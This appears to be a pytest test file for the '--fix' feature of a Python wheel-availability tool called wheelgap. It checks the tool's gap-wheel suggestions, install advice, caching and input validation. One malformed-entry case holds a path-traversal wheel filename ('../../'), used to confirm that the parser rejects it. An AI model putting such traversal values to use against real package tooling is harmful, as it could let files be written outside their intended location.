"""--fix: which gaps a wheel on wheelgap's gap wheel index fills (wheelgap.gapwheels), from the fake list in
conftest.py (the autouse gap_wheels fixture): never the network."""

import json
import tomllib
import urllib.error
from datetime import UTC, datetime

import pytest
from conftest import FAKE_INDEX
from packaging.requirements import Requirement
from test_cli import _assert_matches_output_schema, run

from wheelgap import cache, cli, fix, gapwheels, pypi, suggest
from wheelgap.check import Row, Status
from wheelgap.sources import Package, Source, load_inputs
from wheelgap.targets import build_targets

INDEX = "https://wheelgap.github.io/wheels/simple/"
DOWNLOAD = "https://github.com/wheelgap/wheels/releases/download/gap-wheels/"
FT_WHEEL = "nowheels-0.9-cp314-cp314t-win_arm64.whl"
NOWHEELS = ["nowheels==0.9", "-p", "3.14t", "-t", "win-arm64"]
NOTHING_FITS = "wheelgap: note: --fix: no wheel on the gap wheel list fetched at "
UNREADABLE = "wheelgap: note: couldn't read the gap wheel list, so --fix suggests no gap wheels"
FIX_HINT = (
    "Run with --fix for a way out: an upgrade where a newer release has the wheel, else wheelgap's gap wheel index."
)


def summary(gaps, upgrade, gap_wheel, none, packages=1, unchecked=0):
    """The first line of the --fix section: only upgrades count as fixed."""
    line = (
        f"--fix: {gaps} gap{'s' * (gaps != 1)} ({packages} package{'s' * (packages != 1)} × "
        f"{'its' if packages == 1 else 'their'} targets): {upgrade} can be fixed by upgrading to an official "
        f"release; {gap_wheel} only by an unofficial gap wheel; {none} {'has' if none == 1 else 'have'} no fix yet"
    )
    if unchecked:
        line += f"; {unchecked} {'was' if unchecked == 1 else 'were'}n't checked for an upgrade"
    return line + "."


def without_fix_hint(output):
    return output.replace(FIX_HINT + "\n", "")


def uv_lock(registry):
    return (
        'version = 1\nrequires-python = ">=3.12"\n\n'
        '[[package]]\nname = "app"\nversion = "0"\nsource = { editable = "." }\n'
        'dependencies = [{ name = "nowheels" }]\n\n'
        f'[[package]]\nname = "nowheels"\nversion = "0.9"\nsource = {{ registry = "{registry}" }}\n'
        'sdist = { url = "https://files.example/nowheels-0.9.tar.gz" }\n'
    )


def gap_wheels_json(capsys, *args):
    code, out, err = run(capsys, *args, "--json")
    data = json.loads(out)
    _assert_matches_output_schema(data)
    return code, data, err


def test_pip_way_for_package_names_and_the_same_exit_code(capsys, fake_pypi, gap_wheels):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL, target="3.14t win-arm64")
    code_plain, out_plain, err_plain = run(capsys, *NOWHEELS)
    assert gap_wheels.calls == 0  # no request without --fix
    code, out, err = run(capsys, *NOWHEELS, "--fix")
    assert gap_wheels.calls == 1
    assert code == code_plain == 1 and err == err_plain
    section = (
        "\n"
        f"{summary(1, 0, 1, 0)}\n"
        "\n"
        f"{gapwheels.HEAD}\n"
        "  nowheels 0.9: win-arm64\n"
        "\n"
        "To install them with pip, add this line to your requirements file:\n"
        f"  --extra-index-url {INDEX}\n"
        "or pass it to pip install:\n"
        f"  pip install --extra-index-url {INDEX} ...\n"
        "If the requirements pin hashes, add each package's hashes to its existing line, keeping the hashes it has "
        "(on a second line for the same package, pip won't use them):\n"
        "  add to the nowheels==0.9 line:\n"
        f"    --hash=sha256:{'ab' * 32}\n"
        f"{gapwheels.PIP_CAVEAT}\n"
        "\n"
        "How these wheels are built and checked: https://wheelgap.github.io/wheels/\n"
    )
    assert out == without_fix_hint(out_plain) + section
    assert "[tool.uv" not in out


def test_pip_way_for_a_requirements_file(capsys, fake_pypi, gap_wheels, tmp_path):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    (tmp_path / "requirements.txt").write_text("nowheels==0.9\n", encoding="utf-8")
    code, out, _ = run(capsys, str(tmp_path / "requirements.txt"), "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert code == 1 and "  nowheels 0.9: win-arm64\n" in out and f"  --extra-index-url {INDEX}\n" in out


# A package a gap wheel fills on two targets: pip allows only the hashes that every line for a package shares, so
# both wheels' hashes go on the package's one existing line, never one line per wheel (#695).
TWO_TARGETS = ["-p", "3.14t", "-t", "win-arm64,win-amd64", "--fix"]
HASHES = f"--hash=sha256:{'ab' * 32} --hash=sha256:{'cd' * 32}"


def _two_target_wheels(gap_wheels):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    gap_wheels.add("nowheels", "0.9", "nowheels-0.9-cp314-cp314t-win_amd64.whl", sha256="cd" * 32)


def test_hashes_of_a_package_on_two_targets_go_on_its_one_line(capsys, fake_pypi, gap_wheels, tmp_path):
    _two_target_wheels(gap_wheels)
    reqs = tmp_path / "requirements.txt"
    reqs.write_text(f"nowheels==0.9 --hash=sha256:{'00' * 32}\n", encoding="utf-8")
    code, out, _ = run(capsys, str(reqs), *TWO_TARGETS)
    assert code == 1
    assert out.endswith(
        "If the requirements pin hashes, add each package's hashes to its existing line, keeping the hashes it has "
        "(on a second line for the same package, pip won't use them):\n"
        "  add to the nowheels==0.9 line:\n"
        f"    {HASHES}\n"
        f"{gapwheels.PIP_CAVEAT}\n"
        "\n"
        "How these wheels are built and checked: https://wheelgap.github.io/wheels/\n"
    )
    assert out.count("--hash=") == 2 and "nowheels==0.9 --hash" not in out  # no line pip would take as a requirement


def test_hashes_of_a_package_on_two_targets_in_markdown(capsys, fake_pypi, gap_wheels):
    _two_target_wheels(gap_wheels)
    code, out, _ = run(capsys, "nowheels==0.9", *TWO_TARGETS, "--markdown")
    assert code == 1
    assert (
        "If the requirements pin hashes, add each package's hashes to its existing line, keeping the hashes it has "
        "(on a second line for the same package, pip won't use them):\n"
        "\n"
        f"- add to the `nowheels==0.9` line: `{HASHES}`\n"
        "\n"
    ) in out
    assert out.count("--hash=") == 2 and "nowheels==0.9 --hash" not in out


def test_hashes_of_a_package_on_two_targets_in_the_snippet(capsys, fake_pypi, gap_wheels, tmp_path):
    _two_target_wheels(gap_wheels)
    reqs = tmp_path / "requirements.txt"
    reqs.write_text("nowheels==0.9\n", encoding="utf-8")
    code, out, _ = run(capsys, str(reqs), *TWO_TARGETS, "--print-gap-wheel-snippet")
    assert code == 1
    assert out.endswith(
        f"--extra-index-url {INDEX}\n"
        "# If the requirements pin hashes, add these to the existing nowheels==0.9 line, keeping the hashes it has "
        f"(not as a line of their own, which pip won't use): {HASHES}\n"
    )


def test_pip_way_for_a_conda_environment_file(capsys, fake_pypi, gap_wheels, tmp_path):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    env = tmp_path / "environment.yml"
    env.write_text("dependencies:\n  - python=3.14\n  - pip:\n    - nowheels==0.9\n", encoding="utf-8")
    code, out, _ = run(capsys, str(env), "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert code == 1 and "  nowheels 0.9: win-arm64\n" in out
    assert f"To install them with pip, add this line to your requirements file:\n  --extra-index-url {INDEX}\n" in out
    assert "lock again" not in out and "[tool.uv" not in out
    code, out, _ = run(capsys, str(env), "-p", "3.14t", "-t", "win-arm64", "--fix", "--explain")
    assert f"pip install --extra-index-url {INDEX} nowheels==0.9" in out


def test_uv_way_for_a_uv_lock_with_direct_and_transitive_packages(capsys, fake_pypi, fixtures, gap_wheels):
    # puresdist is a direct dependency of the uvproj project; nativeext comes in through fastlib.
    gap_wheels.add("puresdist", "1.0", "puresdist-1.0-cp314-cp314t-win_arm64.whl")
    gap_wheels.add("nativeext", "0.3", "nativeext-0.3-cp314-cp314t-win_arm64.whl")
    args = [str(fixtures / "uvproj" / "uv.lock"), "-p", "3.14t", "-t", "win-arm64"]
    code_plain, out_plain, _ = run(capsys, *args)
    code, out, _ = run(capsys, *args, "--fix")
    assert code == code_plain == 1
    assert out.removeprefix(without_fix_hint(out_plain)) == (
        "\n"
        f"{summary(4, 0, 2, 2, packages=4)}\n"
        "\n"
        "No fix yet:\n"
        "  fastlib 2.0.0: no newer release has a wheel for win-arm64\n"
        "  winonly 311: no newer release has a wheel for win-arm64\n"
        "\n"
        # Not in FAKE_INDEX: a 404, as pypi.org gives for a name it doesn't have.
        "Newer releases of nativeext, puresdist weren't looked up: the lookup failed (HTTP 404).\n"
        "\n"
        f"{gapwheels.HEAD}\n"
        "  nativeext 0.3: win-arm64\n"
        "  puresdist 1.0: win-arm64\n"
        "\n"
        "To install them with uv, add this to pyproject.toml, then run uv lock:\n"
        "\n"
        "[[tool.uv.index]]\n"
        'name = "wheelgap"\n'
        f'url = "{INDEX}"\n'
        "explicit = true\n"
        "\n"
        "[tool.uv.sources]\n"
        'nativeext = { index = "wheelgap" }\n'
        'puresdist = { index = "wheelgap" }\n'
        "\n"
        "nativeext comes in through fastlib; uv only applies [tool.uv.sources] to direct dependencies, so also list "
        '"nativeext" where fastlib is (the same dependencies, dependency group or extra).\n'
        f"{gapwheels.UV_MERGE}\n"
        "\n"
        "How these wheels are built and checked: https://wheelgap.github.io/wheels/\n"
    )
    assert "--extra-index-url" not in out


def test_uv_note_when_the_lock_cant_tell_whether_a_package_is_direct():
    target = build_targets(["3.14t"], ["win-arm64"])[0]
    wheel = gapwheels.parse(
        {"schema": 1, "wheels": [{"name": "x", "version": "1", "wheel": "x-1-py3-none-any.whl", "sha256": "0" * 64}]}
    )[0]  # type: ignore[index]
    row = Row(Package("x", "1"), {target: Status.SOURCE})  # no dependency path
    fill = gapwheels.Fill(row, target, wheel, Source("uv.lock", kind="uv"))
    assert (
        "wheelgap can't tell whether x is a direct dependency; uv only applies [tool.uv.sources] to direct "
        'dependencies, so to be safe also list "x" as one.'
    ) in gapwheels.text_lines([fill], False)
    assert "- wheelgap can't tell whether `x` is a direct dependency; uv only applies `[tool.uv.sources]`" in "\n".join(
        gapwheels.markdown_lines([fill], False)
    )


def test_package_names_that_need_quoting_in_toml():
    assert gapwheels._toml_key("zope.interface") == '"zope.interface"'
    assert gapwheels._toml_key("rpds-py") == "rpds-py"


@pytest.mark.parametrize(
    ("args", "entry", "note"),
    [
        # Another version of the package.
        (NOWHEELS, ("nowheels", "0.8", "nowheels-0.8-cp314-cp314t-win_arm64.whl"), True),
        # A cp314 wheel doesn't install on free-threaded 3.14t.
        (NOWHEELS, ("nowheels", "0.9", "nowheels-0.9-cp314-cp314-win_arm64.whl"), True),
        # A 3.14t wheel doesn't install on 3.14.
        (["nowheels==0.9", "-p", "3.14", "-t", "win-arm64"], ("nowheels", "0.9", FT_WHEEL), True),
        # Another platform.
        (NOWHEELS, ("nowheels", "0.9", "nowheels-0.9-cp314-cp314t-win_amd64.whl"), True),
        # An ignored gap isn't a gap.
        ([*NOWHEELS, "--ignore", "nowheels:win-arm64"], ("nowheels", "0.9", FT_WHEEL), False),
        # A wheel cell: purewheel has a wheel everywhere, so nothing is asked.
        (
            ["purewheel==3.1", "-p", "3.14t", "-t", "win-arm64"],
            ("purewheel", "3.1", "purewheel-3.1-cp314-cp314t-win_arm64.whl"),
            False,
        ),
    ],
)
def test_no_suggestion(capsys, fake_pypi, gap_wheels, args, entry, note):
    gap_wheels.add(*entry)
    code_plain, _, _ = run(capsys, *args)
    code, out, err = run(capsys, *args, "--fix")
    assert code == code_plain and "gap wheel index has" not in out
    assert (NOTHING_FITS in err) is note
    _, data, _ = gap_wheels_json(capsys, *args, "--fix")
    assert data["gap_wheels"] == []


def test_entry_requires_python_must_admit_the_target(capsys, fake_pypi, gap_wheels):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL, requires_python=">=3.15")
    _, data, err = gap_wheels_json(capsys, *NOWHEELS, "--fix")
    assert data["gap_wheels"] == [] and NOTHING_FITS in err


def test_entry_requires_python_null_means_no_limit(capsys, fake_pypi, gap_wheels):
    # The wheels pipeline writes null when PyPI states no Requires-Python.
    gap_wheels.add("nowheels", "0.9", FT_WHEEL, requires_python=None)
    _, data, _ = gap_wheels_json(capsys, *NOWHEELS, "--fix")
    assert [g["wheel"] for g in data["gap_wheels"]] == [FT_WHEEL]
    (entry,) = gapwheels.parse({"schema": 1, "wheels": [{**GOOD, "requires_python": None}]})
    assert entry.requires_python is None


def test_private_package_gets_no_suggestion_and_no_request(capsys, fake_pypi, gap_wheels, tmp_path):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    (tmp_path / "uv.lock").write_text(uv_lock("https://pkgs.example.com/simple"), encoding="utf-8")
    code, data, err = gap_wheels_json(capsys, str(tmp_path / "uv.lock"), "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert code == 1 and data["gap_wheels"] == [] and gap_wheels.calls == 0
    # Nor a command-line name that the lock places on a private index: it may be that same package.
    args = [str(tmp_path / "uv.lock"), "nowheels==0.9", "-p", "3.14t", "-t", "win-arm64", "--fix"]
    _, data, _ = gap_wheels_json(capsys, *args)
    assert data["gap_wheels"] == [] and gap_wheels.calls == 0


def test_no_binary_gets_no_suggestion(capsys, fake_pypi, gap_wheels, tmp_path):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    (tmp_path / "requirements.txt").write_text("--no-binary nowheels\nnowheels==0.9\n", encoding="utf-8")
    _, data, _ = gap_wheels_json(capsys, str(tmp_path / "requirements.txt"), "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert data["gap_wheels"] == []  # pip wouldn't use the gap wheel either


def test_json_key_only_with_fix(capsys, fake_pypi, gap_wheels):
    gap_wheels.add("nowheels", "0.9", "nowheels-0.9-cp314-cp314t-win_arm64.whl", sha256="cd" * 32)
    code_plain, plain, _ = gap_wheels_json(capsys, *NOWHEELS, "-p", "3.14")
    code, data, _ = gap_wheels_json(capsys, *NOWHEELS, "-p", "3.14", "--fix")
    assert "gap_wheels" not in plain and code == code_plain == 1
    assert data["gap_wheels"] == [
        {
            "name": "nowheels",
            "version": "0.9",
            "target": "3.14t win-arm64",  # the target label, as in "targets"
            "wheel": FT_WHEEL,
            "url": DOWNLOAD + FT_WHEEL,
            "sha256": "cd" * 32,
            "unofficial": True,
            "fallback": False,  # no newer release fixes it: the gap wheel is the only fix
        }
    ]
    assert data["fix_summary"] == {
        "gaps": 2,
        "upgrade": 0,
        "gap_wheel": 1,
        "none": 1,
        "not_looked_up": 0,
        "uv_may_fork": 0,
    }
    assert [p["fix"] for p in data["packages"]] == [
        {
            "3.14t win-arm64": {
                "kind": "gap_wheel",
                "wheel": FT_WHEEL,
                "url": DOWNLOAD + FT_WHEEL,
                "sha256": "cd" * 32,
                "unofficial": True,
            },
            "3.14 win-arm64": {
                "kind": "none",
                "reason": "no_newer_release",
                "abi3_only": False,
                "build_packages": None,
            },
        }
    ]
    for p in data["packages"]:
        del p["fix"]
    # Nothing else changes.
    assert {k: v for k, v in data.items() if k not in ("gap_wheels", "fix_summary", "fix_commands")} == plain


def test_markdown_section(capsys, fixtures, gap_wheels):
    gap_wheels.add("puresdist", "1.0", "puresdist-1.0-cp314-cp314t-win_arm64.whl")
    _, out, _ = run(
        capsys, str(fixtures / "uvproj" / "uv.lock"), "-p", "3.14t", "-t", "win-arm64", "--fix", "--markdown"
    )
    assert "#### Gap wheels\n" in out and "- `puresdist 1.0: win-arm64`\n" in out
    assert FIX_HINT not in out
    assert '```toml\n[[tool.uv.index]]\nname = "wheelgap"\n' in out and 'puresdist = { index = "wheelgap" }\n```' in out
    _, out, _ = run(capsys, *NOWHEELS, "--markdown")
    assert "Gap wheels" not in out


def test_fix_hint_in_text_and_markdown_never_reads_the_list(capsys, fake_pypi, gap_wheels):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    code, out, _ = run(capsys, *NOWHEELS)
    assert code == 1 and f"Run with --explain to see which wheels were rejected and why.\n{FIX_HINT}\n" in out
    code, out, _ = run(capsys, *NOWHEELS, "--explain")
    assert code == 1 and FIX_HINT in out
    code, out, _ = run(capsys, *NOWHEELS, "--markdown")
    assert code == 1 and out.rstrip().endswith(FIX_HINT)
    assert gap_wheels.calls == 0


COUNTED_HINT = (
    "Run with --fix for a way out: an upgrade where a newer release has the wheel, else wheelgap's gap wheel index, "
    "which has a wheel for 1 of these gaps."
)


def fix_hint_lines(out: str) -> list[str]:
    return [line for line in out.splitlines() if line.startswith("Run with --fix")]


def cache_gap_wheel_list(gap_wheels, *wheels: str, name: str = "nowheels", version: str = "0.9") -> None:
    """Leave a gap wheel list with these wheels in the cache, as a --fix run would, and make any fetch after it fail:
    a run without --fix must not make one (gap_wheels.calls counts them)."""
    for wheel in wheels:
        gap_wheels.add(name, version, wheel)
    cache.save_gap_wheels(pypi.GAP_WHEELS_URL, gap_wheels.doc)
    gap_wheels.doc = urllib.error.URLError("a run without --fix must never fetch the gap wheel list")


@pytest.mark.parametrize("format_flags", [(), ("--markdown",)])
@pytest.mark.parametrize(
    ("list_state", "cache_flags", "expected"),
    [
        ("fitting", (), COUNTED_HINT),
        ("other-platform", (), None),
        ("absent", (), FIX_HINT),
        ("fitting", ("--no-cache",), FIX_HINT),
        ("other-platform", ("--no-cache",), FIX_HINT),
        ("other-platform", ("--online",), FIX_HINT),
    ],
)
def test_fix_hint_uses_only_the_cached_list(
    capsys, fake_pypi, gap_wheels, format_flags, list_state, cache_flags, expected
):
    if list_state == "absent":
        gap_wheels.doc = urllib.error.URLError("a run without --fix must never fetch the gap wheel list")
    else:
        other = "nowheels-0.9-cp314-cp314t-win_amd64.whl"
        cache_gap_wheel_list(gap_wheels, FT_WHEEL if list_state == "fitting" else other)
    _, out, _ = run(capsys, *NOWHEELS, *format_flags, *cache_flags)
    assert fix_hint_lines(out) == ([expected] if expected else [])
    assert gap_wheels.calls == 0


def test_fix_hint_counts_the_cells_the_cached_list_fills(capsys, fake_pypi, gap_wheels):
    cache_gap_wheel_list(gap_wheels, FT_WHEEL, "nowheels-0.9-cp314-cp314t-win_amd64.whl")
    _, out, _ = run(capsys, "nowheels==0.9", "-p", "3.14t", "-t", "win-arm64,win-amd64,linux-x86_64")
    assert fix_hint_lines(out) == [COUNTED_HINT.replace("for 1 of", "for 2 of")]
    assert gap_wheels.calls == 0


def test_fix_hint_goes_back_to_the_plain_line_when_the_cached_list_is_too_old(
    capsys, fake_pypi, gap_wheels, monkeypatch
):
    now = 1_700_000_000.0
    monkeypatch.setattr(cache, "_now", lambda: now)
    cache_gap_wheel_list(gap_wheels, "nowheels-0.9-cp314-cp314t-win_amd64.whl")  # fills nothing of this run
    now += cache.GAP_WHEELS_MAX_AGE - 60
    _, out, _ = run(capsys, *NOWHEELS)
    assert fix_hint_lines(out) == []
    now += 120  # past the list's hour: it says nothing about the index any more
    _, out, _ = run(capsys, *NOWHEELS)
    assert fix_hint_lines(out) == [FIX_HINT]
    assert gap_wheels.calls == 0


def test_fix_hint_goes_back_to_the_plain_line_when_the_cached_list_is_unusable(
    capsys, fake_pypi, gap_wheels, lookup_cache
):
    cache_gap_wheel_list(gap_wheels, FT_WHEEL)
    entries = list(lookup_cache.glob("*.json"))
    assert entries
    for entry in entries:
        entry.write_bytes(b"not json")
    _, out, _ = run(capsys, *NOWHEELS)
    assert fix_hint_lines(out) == [FIX_HINT] and gap_wheels.calls == 0


@pytest.mark.parametrize("flags", [("-q",), ("--json",), ("--index-url", "https://pkgs.example.com/simple")])
def test_no_fix_hint_from_a_cached_list_where_the_plain_hint_is_omitted(
    capsys, fake_pypi, fake_simple, gap_wheels, flags
):
    cache_gap_wheel_list(gap_wheels, FT_WHEEL)
    _, out, _ = run(capsys, *NOWHEELS)
    assert fix_hint_lines(out) == [COUNTED_HINT]
    _, out, _ = run(capsys, *NOWHEELS, *flags)
    assert "Run with --fix" not in out and gap_wheels.calls == 0


def test_no_fix_hint_from_a_cached_list_when_offline(capsys, fixtures, gap_wheels):
    # The uvproj lock records its files, so --offline can read it; the cached list fills puresdist's gap there.
    lock = str(fixtures / "uvproj" / "uv.lock")
    cache_gap_wheel_list(gap_wheels, "puresdist-1.0-cp314-cp314t-win_arm64.whl", name="puresdist", version="1.0")
    _, out, _ = run(capsys, lock, "-p", "3.14t", "-t", "win-arm64")
    assert fix_hint_lines(out) == [COUNTED_HINT]
    _, out, _ = run(capsys, lock, "-p", "3.14t", "-t", "win-arm64", "--offline")
    assert "Run with --fix" not in out and gap_wheels.calls == 0


def test_no_fix_hint_from_a_cached_list_with_a_mirror(capsys, fake_pypi, gap_wheels, monkeypatch):
    cache_gap_wheel_list(gap_wheels, FT_WHEEL)
    monkeypatch.setenv("WHEELGAP_INDEX_URL", "https://mirror.example.com/pypi")
    _, out, _ = run(capsys, *NOWHEELS)
    assert "Run with --fix" not in out and gap_wheels.calls == 0


def test_no_fix_hint_from_a_cached_list_for_a_no_binary_or_private_package(capsys, fake_pypi, gap_wheels, tmp_path):
    cache_gap_wheel_list(gap_wheels, FT_WHEEL)
    req = tmp_path / "requirements.txt"
    req.write_text("--no-binary nowheels\nnowheels==0.9\n", encoding="utf-8")
    _, out, _ = run(capsys, str(req), "-p", "3.14t", "-t", "win-arm64")
    assert "Run with --fix" not in out
    (tmp_path / "uv.lock").write_text(uv_lock("https://pkgs.example.com/simple"), encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.14t", "-t", "win-arm64", "--markdown")
    assert "Run with --fix" not in out and gap_wheels.calls == 0


@pytest.mark.parametrize("flags", [("--fix",), ("-q",), ("--json",)])
def test_fix_hint_omitted_for_other_output_modes(capsys, fake_pypi, gap_wheels, flags):
    _, out, _ = run(capsys, *NOWHEELS, *flags)
    assert FIX_HINT not in out


def test_fix_hint_omitted_when_offline_or_another_index(capsys, fixtures, fake_pypi, fake_simple, gap_wheels, tmp_path):
    lock = fixtures / "uvproj" / "uv.lock"
    _, out, _ = run(capsys, str(lock), "-p", "3.14t", "-t", "win-arm64", "--offline")
    assert FIX_HINT not in out
    (tmp_path / "uv.lock").write_text(lock.read_text(encoding="utf-8"), encoding="utf-8")
    (tmp_path / "pyproject.toml").write_text("[tool.wheelgap]\noffline = true\n", encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.14t", "-t", "win-arm64")
    assert FIX_HINT not in out
    _, out, _ = run(capsys, *NOWHEELS, "--index-url", "https://pkgs.example.com/simple")
    assert FIX_HINT not in out and gap_wheels.calls == 0


def test_fix_hint_omitted_for_no_binary_or_private_package(capsys, fake_pypi, gap_wheels, tmp_path):
    req = tmp_path / "requirements.txt"
    req.write_text("--no-binary nowheels\nnowheels==0.9\n", encoding="utf-8")
    _, out, _ = run(capsys, str(req), "-p", "3.14t", "-t", "win-arm64")
    assert FIX_HINT not in out
    (tmp_path / "uv.lock").write_text(uv_lock("https://pkgs.example.com/simple"), encoding="utf-8")
    _, out, _ = run(capsys, str(tmp_path / "uv.lock"), "-p", "3.14t", "-t", "win-arm64", "--markdown")
    assert FIX_HINT not in out and gap_wheels.calls == 0


def test_quiet_keeps_the_section_and_drops_the_nothing_fits_note(capsys, fake_pypi, gap_wheels):
    _, out, err = run(capsys, *NOWHEELS, "--fix", "-q")
    assert "gap wheel index" not in out and NOTHING_FITS not in err
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    _, out, _ = run(capsys, *NOWHEELS, "--fix", "-q")
    assert "  nowheels 0.9: win-arm64\n" in out


@pytest.mark.parametrize(
    "doc",
    [
        urllib.error.URLError("unreachable"),
        urllib.error.HTTPError(pypi.GAP_WHEELS_URL, 404, "Not Found", {}, None),  # type: ignore[arg-type]
        json.JSONDecodeError("Expecting value", "<html>", 0),
        TimeoutError("timed out"),
        [],
        {"schema": 2, "wheels": []},
        {"schema": 1, "wheels": {}},
        {"schema": 1},
    ],
)
def test_unreadable_list_is_a_note_with_the_same_exit_code(capsys, fake_pypi, gap_wheels, doc):
    gap_wheels.doc = doc
    code_plain, out_plain, _ = run(capsys, *NOWHEELS)
    code, out, err = run(capsys, *NOWHEELS, "--fix")
    assert code == code_plain == 1
    assert out == without_fix_hint(out_plain) + (
        f"\n{summary(1, 0, 0, 1)}\n\nNo fix yet:\n  nowheels 0.9: no newer release has a wheel for win-arm64\n"
    )
    assert UNREADABLE in err and NOTHING_FITS not in err
    _, out, err = run(capsys, *NOWHEELS, "--fix", "-q")
    assert UNREADABLE in err  # even with -q: otherwise it would read as "nothing fits"


GOOD = {"name": "nowheels", "version": "0.9", "wheel": FT_WHEEL, "sha256": "ab" * 32}


@pytest.mark.parametrize(
    "bad",
    [
        "not an entry",
        {**GOOD, "name": "no wheels"},
        {**GOOD, "name": 1},
        {k: v for k, v in GOOD.items() if k != "name"},
        {**GOOD, "version": "not a version"},
        {**GOOD, "version": 0.9},
        {**GOOD, "wheel": "nowheels-0.9.tar.gz"},
        {**GOOD, "wheel": "nowheels-0.9-cp314t-win_arm64.whl"},  # no ABI tag
        {**GOOD, "wheel": "other-0.9-cp314-cp314t-win_arm64.whl"},  # another project
        {**GOOD, "wheel": "nowheels-1.0-cp314-cp314t-win_arm64.whl"},  # another version
        {**GOOD, "wheel": "nowheels-0.9-cp314-cp314t-../../win_arm64.whl"},
        {**GOOD, "sha256": "AB" * 32},
        {**GOOD, "sha256": "ab" * 31},
        {**GOOD, "sha256": None},
        {**GOOD, "requires_python": ">=three"},
        {**GOOD, "requires_python": 3.9},
    ],
)
def test_malformed_entries_are_dropped_whole(capsys, fake_pypi, gap_wheels, bad):
    assert gapwheels.parse({"schema": 1, "wheels": [bad]}) == []
    good = gapwheels.parse({"schema": 1, "wheels": [bad, GOOD]})
    assert good is not None and [w.wheel for w in good] == [FT_WHEEL]
    gap_wheels.doc = {"schema": 1, "wheels": [bad]}
    _, data, err = gap_wheels_json(capsys, *NOWHEELS, "--fix")
    assert data["gap_wheels"] == [] and NOTHING_FITS in err and UNREADABLE not in err


def test_equal_versions_match_and_the_entry_target_is_not_used(capsys, fake_pypi, gap_wheels):
    # 0.9.0 == 0.9; the entry's own target text is ignored: the wheel's tags decide.
    gap_wheels.add("NoWheels", "0.9.0", "nowheels-0.9.0-cp314-cp314t-win_arm64.whl", target="3.13 linux-x86_64")
    _, data, _ = gap_wheels_json(capsys, *NOWHEELS, "--fix")
    assert [(g["name"], g["target"], g["wheel"]) for g in data["gap_wheels"]] == [
        ("nowheels", "win-arm64", "nowheels-0.9.0-cp314-cp314t-win_arm64.whl")
    ]


def test_offline_refuses_fix(capsys, fixtures, gap_wheels, tmp_path):
    code, _, err = run(capsys, str(fixtures / "uvproj" / "uv.lock"), "--offline", "--fix")
    assert code == 2 and "--offline: --fix would read the gap wheel list from wheelgap.github.io" in err
    (tmp_path / "uv.lock").write_text((fixtures / "uvproj" / "uv.lock").read_text(encoding="utf-8"), encoding="utf-8")
    (tmp_path / "pyproject.toml").write_text("[tool.wheelgap]\noffline = true\n", encoding="utf-8")
    code, out, err = run(capsys, str(tmp_path / "uv.lock"), "--fix", "--json")
    assert code == 2 and "offline = true in [tool.wheelgap]: --fix would read" in err and "pass --online" in err
    assert json.loads(out)["error"]["type"] == "SourceError"
    assert gap_wheels.calls == 0


def test_another_index_makes_no_request(capsys, fake_pypi, fake_simple, gap_wheels, monkeypatch, tmp_path):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    code_plain, _, _ = run(capsys, *NOWHEELS, "--index-url", "https://pkgs.example.com/simple")
    code, data, err = gap_wheels_json(capsys, *NOWHEELS, "--fix", "--index-url", "https://pkgs.example.com/simple")
    assert code == code_plain == 1 and data["gap_wheels"] == [] and gap_wheels.calls == 0
    assert "wheelgap: note: --fix is off with --index-url: packages may come from another index" in err
    (tmp_path / "pyproject.toml").write_text(
        '[tool.wheelgap]\nindex-url = "https://pkgs.example.com/simple"\n', encoding="utf-8"
    )
    (tmp_path / "requirements.txt").write_text("nowheels==0.9\n", encoding="utf-8")
    _, out, err = run(capsys, str(tmp_path / "requirements.txt"), "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert "--fix is off with index-url in [tool.wheelgap]" in err and "gap wheel index has" not in out
    monkeypatch.setenv("WHEELGAP_INDEX_URL", "https://mirror.example.com/pypi")
    _, out, err = run(capsys, *NOWHEELS, "--fix")
    assert "--fix is off with WHEELGAP_INDEX_URL" in err and "gap wheel index has" not in out
    assert gap_wheels.calls == 0
    _, _, err = run(capsys, *NOWHEELS, "--fix", "-q")
    assert "--fix is off" not in err


def test_fetch_reads_the_whole_list_once_with_a_cap(gap_wheels, monkeypatch):
    seen = []

    def fetch_json(url, timeout=20.0, attempts=4, max_bytes=None, deadline=None):
        seen.append((url, attempts, max_bytes))
        return {"schema": 1, "wheels": []}

    monkeypatch.setattr(pypi, "fetch_json", fetch_json)
    assert gap_wheels.real() == {"schema": 1, "wheels": []}
    assert seen == [("https://wheelgap.github.io/wheels/data/gap-wheels.json", 2, pypi.GAP_WHEELS_MAX_BYTES)]


def _fill(kind, label="input", via=None):
    target = build_targets(["3.14t"], ["win-arm64"])[0]
    wheel = gapwheels.parse(
        {"schema": 1, "wheels": [{"name": "x", "version": "1", "wheel": "x-1-py3-none-any.whl", "sha256": "0" * 64}]}
    )[0]  # type: ignore[index]
    row = Row(Package("x", "1"), {target: Status.SOURCE})
    if via is not None:
        row.via[target] = via
    return gapwheels.Fill(row, target, wheel, Source(label, kind=kind))


def test_packages_it_couldnt_place_on_pypi_get_a_note_not_nothing_fits(capsys, fake_pypi, gap_wheels, tmp_path):
    gap_wheels.add("nowheels", "0.9", FT_WHEEL)
    req = tmp_path / "requirements.txt"
    req.write_text("--extra-index-url https://pkgs.example.com/simple\nnowheels==0.9\n", encoding="utf-8")
    code, data, err = gap_wheels_json(capsys, str(req), "-p", "3.14t", "-t", "win-arm64", "--fix")
    assert data["gap_wheels"] == [] and gap_wheels.calls == 0
    assert "--fix didn't check nowheels: wheelgap can't tell they come from PyPI" in err
    assert NOTHING_FITS not in err


def test_lockfiles_get_lock_advice_not_requirements_advice():
    text = "\n".join(gapwheels.text_lines([_fill("pylock", "pylock.toml")], False))
    assert "--extra-index-url" not in text and "[tool.uv" not in text
    assert f"pylock.toml pins each file, so add {INDEX} as an index" in text
